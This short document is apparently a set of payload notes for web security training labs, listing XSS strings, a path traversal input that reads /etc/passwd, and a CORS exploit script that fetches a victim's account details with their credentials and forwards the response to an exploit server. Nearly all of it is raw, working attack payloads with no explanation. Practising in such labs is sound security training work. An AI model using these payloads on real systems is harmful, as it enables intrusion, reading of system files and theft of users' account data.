###xss
'-alert(1)-'
<img src=1 onerror=alert(1)>

###file traversal-
../../../etc/passwd

###cors:
exploit server- 
<script>
        const request = new XMLHttpRequest();
        request.open('GET', 'https://LAB-ID.web-security-academy.net/accountDetails', true);

        request.onload = function() {
           window.location.href = '/myKey?key=' + request.responseText;
        };

        request.withCredentials = true;
        request.send();
</script>
